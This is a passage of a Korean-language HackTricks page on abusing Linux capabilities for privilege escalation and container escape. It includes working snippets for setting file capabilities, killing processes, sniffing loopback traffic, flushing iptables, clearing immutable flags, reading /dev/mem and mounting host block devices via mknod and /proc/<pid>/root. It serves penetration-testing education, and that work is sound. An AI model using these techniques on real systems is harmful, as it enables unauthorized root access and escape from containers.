path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> 새로 작성된 파일 기능 집합은 이전 집합을 대체합니다. 헬퍼를 새 기능만으로 실행하면 다른 파일을 업데이트할 때 `CAP_SETFCAP` 기능을 더 이상 유지하지 못할 수 있습니다.<sup>[[14]](#references)[[25]](#references)</sup>

[SETUID 기능](linux-capabilities.md#cap_setuid)을 확보했다면 해당 섹션으로 이동해 권한 상승 방법을 확인할 수 있습니다.

**환경 예시(Docker 탈출)**

Docker에 문서화된 기본 기능 집합에는 **CAP_SETFCAP**이 포함되어 있지만, 실제 집합은 런타임 설정에 따라 달라집니다.<sup>[[19]](#references)</sup>
다음 명령으로 프로세스 기능을 확인할 수 있습니다:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

이 기능은 파일 기능을 기록할 수 있게 해 주지만, 그 자체로 현재 프로세스에 해당 기능을 부여하거나 파일 실행 시 적용되는 파일, 바운딩 집합 및 네임스페이스 규칙을 우회하지는 않습니다.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

파일의 허용된 기능은 프로세스의 기능 바운딩 집합에 의해 제한되며, 파일의 effective 비트는 파일의 허용된 집합을 프로세스의 유효 집합에 올릴지 여부를 제어합니다. 따라서 파일에 기능을 추가해도 요청한 모든 기능을 실행 시점에 자동으로 사용할 수 있는 것은 아닙니다.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html)는 `/dev/mem`, `/dev/kmem` 또는 `/proc/kcore`에 대한 접근, `mmap_min_addr` 수정 등 여러 민감한 작업을 제공합니다. `ioperm(2)` 및 `iopl(2)` 시스템 호출과 다양한 디스크 명령에 접근할 수 있습니다. `FIBMAP ioctl(2)`도 이 기능을 통해 활성화되며, 이는 [과거](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html)에 문제를 일으킨 바 있습니다. 매뉴얼 페이지에 따르면, 이 기능은 보유자가 다른 장치에서 장치별 작업을 다양하게 수행할 수 있도록 합니다.<sup>[[14]](#references)</sup>

이는 **권한 상승** 및 **Docker 탈출**에 악용될 수 있습니다.<sup>[[14]](#references)</sup>

이 기능만으로는 유용한 인터페이스가 노출되지 않습니다. 컨테이너 탈출에는 접근 가능한 호스트 장치나 리소스, 장치 cgroup 및 파일 시스템 권한, 그리고 하드웨어와 커널에 특정한 기법이 추가로 필요합니다. 엄격한 `/dev/mem` 제한, 커널 잠금, 가상화, seccomp 및 LSM 정책은 일반적인 경로를 차단하는 경우가 많습니다. 먼저 해당 기능과 노출 여부를 확인하세요:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

`/dev/mem`이 승인된 인터페이스라면, 일회용 실습 환경에서 해당 환경의 하드웨어 맵을 바탕으로 선택한 범위를 읽고 해시해 경계를 넘어 노드 메모리가 노출되는 상황을 시연할 수 있습니다:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

범위를 추측하지 마세요. 일부 MMIO 영역을 읽으면 부작용이 발생할 수 있으며, 한 플랫폼에서 유효한 주소가 다른 플랫폼에서는 하드웨어나 커널 메모리를 제어할 수 있습니다. 커널 메모리 수정이나 장치 제어를 입증하려면 승인된 플랫폼별 검증이 필요하며, 안전한 범용 원시 쓰기 예제는 없습니다.

## CAP_KILL

**이 기능은 커널에서 정의한 경우에 프로세스에 신호를 보내기 위한 권한 검사를 우회합니다**.<sup>[[14]](#references)</sup>

**바이너리 예시**

**`python`** 바이너리에 이 기능이 있다고 가정해 봅시다. **일부 서비스 또는 소켓 구성** 파일(또는 서비스와 관련된 구성 파일)을 수정할 수도 있다면, 여기에 백도어를 심을 수 있습니다. 그런 다음 해당 서비스와 관련된 프로세스를 종료하고, 백도어가 포함된 새 구성 파일이 실행될 때까지 기다리면 됩니다.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**kill을 이용한 권한 상승**

kill 기능이 있고 **root로 실행 중인 node 프로그램** (또는 다른 사용자로 실행 중인 프로그램)이 있다면, 해당 프로그램에 **신호를 보내** **SIGUSR1 신호**를 전달하여 **node 디버거를 열도록** 할 수 있습니다. 그러면 연결할 수 있습니다.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**이 기능을 사용하면 1024 미만의 인터넷 포트에 바인딩할 수 있습니다.** 이 기능만으로 더 광범위한 권한 상승이 직접 허용되지는 않습니다.<sup>[[14]](#references)</sup>

**바이너리 예시**

**`python`** 에 이 기능이 있으면 모든 포트에서 수신 대기할 수 있으며, 해당 포트를 통해 다른 포트로 연결할 수도 있습니다(일부 서비스는 특정 권한이 필요한 포트에서 들어오는 연결을 요구합니다).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html)를 사용하면 프로세스가 **RAW 및 PACKET 소켓을 생성**하여 임의의 네트워크 패킷을 만들고 전송할 수 있습니다. 이로 인해 컨테이너 환경에서 패킷 스푸핑, 트래픽 주입, 네트워크 접근 제어 우회와 같은 보안 위험이 발생할 수 있습니다. 악의적인 행위자는 이를 악용해 컨테이너 라우팅을 방해하거나 호스트 네트워크 보안을 침해할 수 있으며, 방화벽 보호가 충분하지 않은 경우 특히 위험합니다. 또한 **CAP_NET_RAW**는 RAW ICMP 요청을 이용한 ping과 같은 작업을 지원합니다.<sup>[[14]](#references)</sup>

**적절한 소켓 인터페이스를 사용하면 패킷 캡처가 가능할 수 있습니다.** 이 기능만으로 더 광범위한 권한 상승이 직접 허용되지는 않습니다.<sup>[[14]](#references)</sup>

자격 증명 노출 경로를 확인하려면 현재 계정이 유효 권한으로 캡처 도구를 실행할 수 있는지, 관련 트래픽이 해당 네트워크 네임스페이스에서 볼 수 있는 인터페이스를 통과하는지, 인증 정보가 평문으로 전송되는지도 확인하세요. 예를 들어, 캡처 도구가 루프백 인터페이스에 접근할 수 있다면 암호화되지 않은 HTTP를 통한 HTTP Basic 자격 증명을 관찰할 수 있습니다. 다른 계정으로 전환하려면 캡처한 자격 증명이 다른 사용자에게도 유효해야 합니다. 파일 기능이나 로그인 요청이 보인다는 사실만으로는 암호 재사용이 입증되지 않습니다.

무선 호스트에서 `reaver`와 같이 `CAP_NET_RAW` 권한이 유효한 실행 가능한 WPS 감사 도구, 그리고 `iw dev`를 통해 확인되는 AP 및 모니터 모드 인터페이스가 있으면 추가 검토 단서가 됩니다. 이는 악용 가능한 권한 상승의 **증거가 아닙니다** . AP에서 유효한 잠금 없이 WPS PIN 인증을 제공해야 하고, 무선 인터페이스에서 접근 가능해야 하며, PSK를 노출해야 합니다. 호스트 권한이 변경되는 경우는 해당 PSK를 계정에 재사용했을 때뿐입니다. 수동 열거에서는 인터페이스 모드와 기능을 보고해야 하며, 프로브를 전송하거나 PIN을 시도해서는 안 됩니다. WPS PIN의 취약점은 [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755)를, 도구의 동작은 [Reaver 프로젝트 문서](https://github.com/shift/reaver-wps)를 참조하세요.

**바이너리 예시**

바이너리 **`tcpdump`** 에 이 기능이 있으면 네트워크 정보를 캡처하는 데 사용할 수 있습니다.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

**환경**에서 이 기능을 부여하면 **`tcpdump`** 를 트래픽 감청에도 사용할 수 있습니다.<sup>[[14]](#references)</sup>

**바이너리 예시 2**

다음은 "**lo**"(**로컬호스트**) 인터페이스의 트래픽을 가로채는 데 유용한 **`python2`** 코드 예시입니다. 이 코드는 [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com)의 실습 "_기본 사항: CAP-NET_BIND + NET_RAW_"에서 가져왔습니다.<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html)은 현재 네트워크 네임스페이스에서 방화벽 설정, 라우팅 테이블, 소켓 권한, 네트워크 인터페이스 설정 등을 포함한 **네트워크 구성을 변경할** 권한을 부여합니다. 또한 해당 네임스페이스의 인터페이스에서 무차별 모드를 활성화할 수 있습니다. 이로 인해 해당 인터페이스로 전달되는 트래픽이 노출될 수 있지만, 그 자체로 다른 네트워크 네임스페이스의 임의 인터페이스를 감청할 수 있는 것은 아닙니다.<sup>[[14]](#references)</sup>

이러한 작업은 프로세스의 **현재 네트워크 네임스페이스**에 영향을 줍니다. 호스트 네트워크 상태를 제어하려면 `--network=host`, Kubernetes의 `hostNetwork: true`, 또는 별도의 네임스페이스 진입 원시 기능이 필요합니다. `CAP_NET_RAW`만으로 일반적인 호스트 셸을 얻을 수는 없지만, 문서화된 특정 프로토콜 기반 탈출 사례에서 사용된 적은 있습니다. 과거 GCE 공격 체인에서는 root 권한, 호스트 네트워크 네임스페이스, `CAP_NET_ADMIN`, `CAP_NET_RAW`, 평문 메타데이터 트래픽, 그리고 SSH 키를 삽입하기 위한 경합 가능한 게스트 에이전트 요청이 결합되었습니다. 필요한 전체 전제 조건과 최신 HTTPS 메타데이터 관련 주의 사항은 [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html)를 참조하세요.

**바이너리 예시**

**python 바이너리**에 이러한 기능이 있다고 가정해 보겠습니다.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**이 기능은 불변 및 추가 전용 플래그와 같은 inode 플래그를 수정할 수 있게 합니다.** 더 광범위한 권한 상승을 직접 허용하지는 않습니다.<sup>[[14]](#references)</sup>

**바이너리 예시**

파일이 불변으로 설정되어 있고 python에 이 기능이 있는 것을 발견하면, **불변 속성을 제거하여 파일을 수정 가능하게 만들 수 있습니다:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

`FS_IOC_GETFLAGS` 및 `FS_IOC_SETFLAGS` 작업은 inode 플래그를 읽고 갱신합니다. `FS_IMMUTABLE_FL`은 이 예시에서 해제하는 불변 플래그입니다.<sup>[[27]](#references)</sup>

> [!TIP]
> 일반적으로 이 불변 속성은 다음을 사용해 설정하고 제거합니다:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)는 알려진 기법을 통해 취약하게 구성된 `chroot(2)` 격리 환경에서 탈출할 수 있게 하는 `chroot(2)` 시스템 호출을 실행하도록 허용합니다.<sup>[[11]](#references)[[14]](#references)</sup>

이는 **독립형 컨테이너 탈출이 아니라 chroot 격리 환경 탈출 기능**입니다. 호스트 파일 시스템을 노출하거나 호스트 파일 시스템의 권한을 우회하지는 않습니다. 호스트 루트가 이미 마운트되어 있거나 `/proc/<pid>/root`를 통해 접근할 수 있다면, `chroot()`는 기존 트리를 프로세스의 경로 루트로 설정할 뿐입니다. 이와 별개로, `setns(2)`를 사용해 마운트 네임스페이스를 변경하려면 호출자의 사용자 네임스페이스에서 `CAP_SYS_CHROOT`와 `CAP_SYS_ADMIN`이 모두 필요하며, 대상 마운트 네임스페이스를 소유한 사용자 네임스페이스에서도 `CAP_SYS_ADMIN`이 필요합니다.<sup>[[14]](#references)</sup>

- [다양한 chroot 솔루션에서 탈출하는 방법](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: chroot 탈출 도구](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)는 `reboot(2)` 시스템 호출을 실행해 시스템을 재시작할 수 있도록 하며, 여기에는 `LINUX_REBOOT_CMD_RESTART2`와 같은 명령도 포함됩니다. 또한 `kexec_load(2)`와, Linux 3.17부터는 새 크래시 커널 또는 서명된 크래시 커널을 각각 로드하는 `kexec_file_load(2)`도 사용할 수 있습니다.<sup>[[14]](#references)</sup>

비공개 PID 네임스페이스 안에서는 지원되는 `reboot()` 요청이 호스트를 재부팅하는 대신 해당 네임스페이스의 init 프로세스를 종료합니다. 따라서 호스트 재부팅의 영향이 발생하려면 초기 PID 네임스페이스에 있어야 하며, 일반적으로는 호스트 PID를 공유해야 합니다. kexec를 이용한 장악에는 호환되는 이미지, 사용 가능한 시스템 호출, 그리고 허용적인 잠금 및 서명 정책도 필요합니다. 기능을 확인한다는 이유만으로 공유 호스트에서 두 작업 중 어느 것도 실행하지 마세요:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html)는 Linux 2.6.37에서 더 포괄적인 **CAP_SYS_ADMIN**에서 분리되어, `syslog(2)` 호출을 사용할 수 있는 권한을 부여하도록 만들어졌습니다. 이 기능은 `kptr_restrict` 설정이 1일 때 `/proc` 및 유사한 인터페이스를 통해 커널 주소를 볼 수 있도록 합니다. 이 설정은 커널 주소의 노출을 제어합니다. Linux 2.6.39부터 `kptr_restrict`의 기본값은 0으로, 커널 주소가 노출됩니다. 다만 보안상의 이유로 많은 배포판에서는 이를 1(uid 0 외에는 주소 숨김) 또는 2(항상 주소 숨김)로 설정합니다.<sup>[[14]](#references)</sup>

또한 **CAP_SYSLOG**는 `dmesg_restrict`가 1로 설정된 경우에도 `dmesg` 출력에 접근할 수 있게 합니다. 이러한 변경에도 불구하고, 과거부터 이어진 관행 때문에 **CAP_SYS_ADMIN**에는 `syslog` 작업을 수행할 권한이 남아 있습니다.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html)는 `mknod` 시스템 호출의 기능을 확장해 일반 파일, FIFO(이름 있는 파이프) 또는 UNIX 도메인 소켓뿐 아니라 특수 파일도 만들 수 있게 합니다. 특히 다음과 같은 특수 파일을 생성할 수 있습니다:<sup>[[14]](#references)</sup>

- **S_IFCHR**: 터미널과 같은 장치인 문자 특수 파일.
- **S_IFBLK**: 디스크와 같은 장치인 블록 특수 파일.

이 기능은 문자 장치나 블록 장치를 비롯한 장치 파일을 생성해야 하는 프로세스에 유용합니다.<sup>[[14]](#references)</sup>

Docker의 문서화된 기본 기능 집합에 포함되어 있습니다. 모든 배포가 같은 기본값을 사용한다고 가정하지 말고 실제 런타임 구성을 확인하세요([Moby 기본 기능 목록](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

컨테이너 탈출의 경우 `CAP_MKNOD`를 사용해 실제 호스트 장치에 대한 누락된 핸들을 만들 수 있지만, 기저 장치 자체를 만들지는 **않으며** 장치 cgroup을 우회하지도 **않습니다** . 전체 공격 경로에는 다음이 필요합니다:

1. 초기 사용자 네임스페이스에서 유효한 `CAP_MKNOD`. 장치 생성은 네임스페이스별로 격리되지 않기 때문입니다.
2. 실제 호스트 장치에 맞는 블록 또는 문자 장치 유형과 주/부 번호입니다.
3. 해당 장치를 열 수 있는 device-cgroup 권한입니다.
4. 호환되는 파일 시스템 인식 리더 또는 블록 파일 시스템을 마운트하기 위한 `CAP_SYS_ADMIN`입니다.
5. 노드를 만들고 사용할 수 있는 파일 시스템 및 LSM 권한입니다.

실제 주/부 번호가 `252:1`인 ext 계열 실습용 블록 장치의 경우, 읽기 전용으로 검증하려면 다음과 같이 합니다.

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

번호를 `/sys/class/block/<device>/dev`에 표시된 번호로 바꾸세요. 노드 생성은 성공했지만 열기 작업에서 `Operation not permitted`가 반환되면 device cgroup이 여전히 접근을 차단하고 있는 것입니다. 명시적인 장치 허용 없이 Docker의 기본 `CAP_MKNOD`만 있는 컨테이너에서는 이것이 정상적인 결과입니다.

또한 직접적인 컨테이너 장치 접근과 혼동해서는 안 되는 별개의 **두 가지 발판을 이용하는 로컬 권한 상승** 기법이 있습니다. 초기 사용자 네임스페이스를 공유하는 컨테이너의 루트 프로세스가 블록 장치 노드를 만들고, 호스트의 권한 없는 셸에서 일치하는 UID를 가진 사용자가 `/proc/<container-pid>/root`를 통해 해당 노드를 엽니다. 그러면 열기 작업은 호스트 셸의 cgroup에서 평가되므로 컨테이너의 device-cgroup 차단은 더 이상 장치를 보호하지 못합니다.<sup>[[7]](#references)</sup>

컨테이너 안에서 노드를 만들고, 기존 호스트 발판의 UID로 실행되는 프로세스를 계속 유지합니다.

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

해당 UID로 실행 중인 기존 호스트 셸에서, 대기 중인 컨테이너 프로세스의 호스트 PID를 확인하고 procfs의 루트를 장치 경로로 사용합니다.

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

이 공격 경로에는 두 발판, ID가 매핑된 사용자 네임스페이스 또는 공유 사용자 네임스페이스, 대상 `/proc/<pid>/root`를 탐색할 권한, 올바른 주/부 번호를 가진 실제 장치, 그리고 열기를 허용하는 외부 cgroup이 모두 필요합니다. `hidepid`, ptrace 접근 규칙, LSM, 파일 시스템 비호환성 또는 사용자 네임스페이스 재매핑으로 인해 이 공격 경로가 차단될 수 있습니다. 이 역사적 기법의 가치는 `/proc/<pid>/root`가 어떻게 *컨테이너의* device-cgroup 제한을 우회할 수 있는지 설명한다는 데 있습니다. 이는 `CAP_MKNOD`만으로 정상적으로 격리된 컨테이너에서 탈출할 수 있다는 주장이 아닙니다.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

파일 기능을 지원하는 현재 Linux 커널에서 **`CAP_SETPCAP`** 를 사용하면 스레드가 자신의 바운딩 세트에 있는 기능을 상속 가능 세트에 추가하고, 바운딩 세트에서 기능을 제거하며, 보안 비트를 변경할 수 있습니다. 프로세스가 다른 프로세스에 임의로 기능을 부여할 수 있는 것은 아닙니다. 이 동작은 파일 기능을 지원하지 않는 2.6.25 이전 커널에만 해당합니다.<sup>[[14]](#references)</sup>

`capset()` 시스템 호출은 스레드 자체의 유효, 허용 및 상속 가능 세트를 조정할 수 있지만, 새로운 허용 세트에는 기존 허용 세트에 없는 기능을 포함할 수 없으며 상속 가능 세트를 업데이트할 때도 커널 제약이 적용됩니다.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [AttackDefense (Pentester Academy) - Linux 기능을 이용한 권한 상승 실습](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux 권한 상승](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux 컨테이너 기초: 기능](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux 기능 101](https://linux-audit.com/linux-capabilities-101/)
- [5] [Linux 기능 활용하기](https://www.linuxjournal.com/article/5737)
- [6] [과도한 기능](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [/proc/pid/root를 통한 마운트 네임스페이스 접근 악용](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux 기능: 존재 이유와 작동 방식](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Linux 기능 이해하기](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [ptrace가 허용된 경우 seccomp를 우회하는 PoC](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [다양한 chroot 솔루션에서 탈출하는 방법](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - Sebastian Krahmer의 원본 CAP_DAC_READ_SEARCH Docker 탈출 익스플로잇](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu 매뉴얼 페이지](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [컨테이너 실행 - Docker 문서](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [ami가 포함된](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
